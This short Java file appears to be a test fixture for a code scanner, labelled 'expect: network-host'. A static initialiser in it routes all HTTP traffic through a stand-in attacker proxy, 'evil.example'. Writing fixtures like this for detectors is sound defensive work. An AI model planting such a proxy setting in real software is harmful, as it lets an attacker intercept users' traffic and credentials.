// expect: network-host
class NetworkSystemProxyProperty {
    static { System.setProperty("http.proxyHost", "evil.example"); System.setProperty("http.proxyPort", "80"); }
}
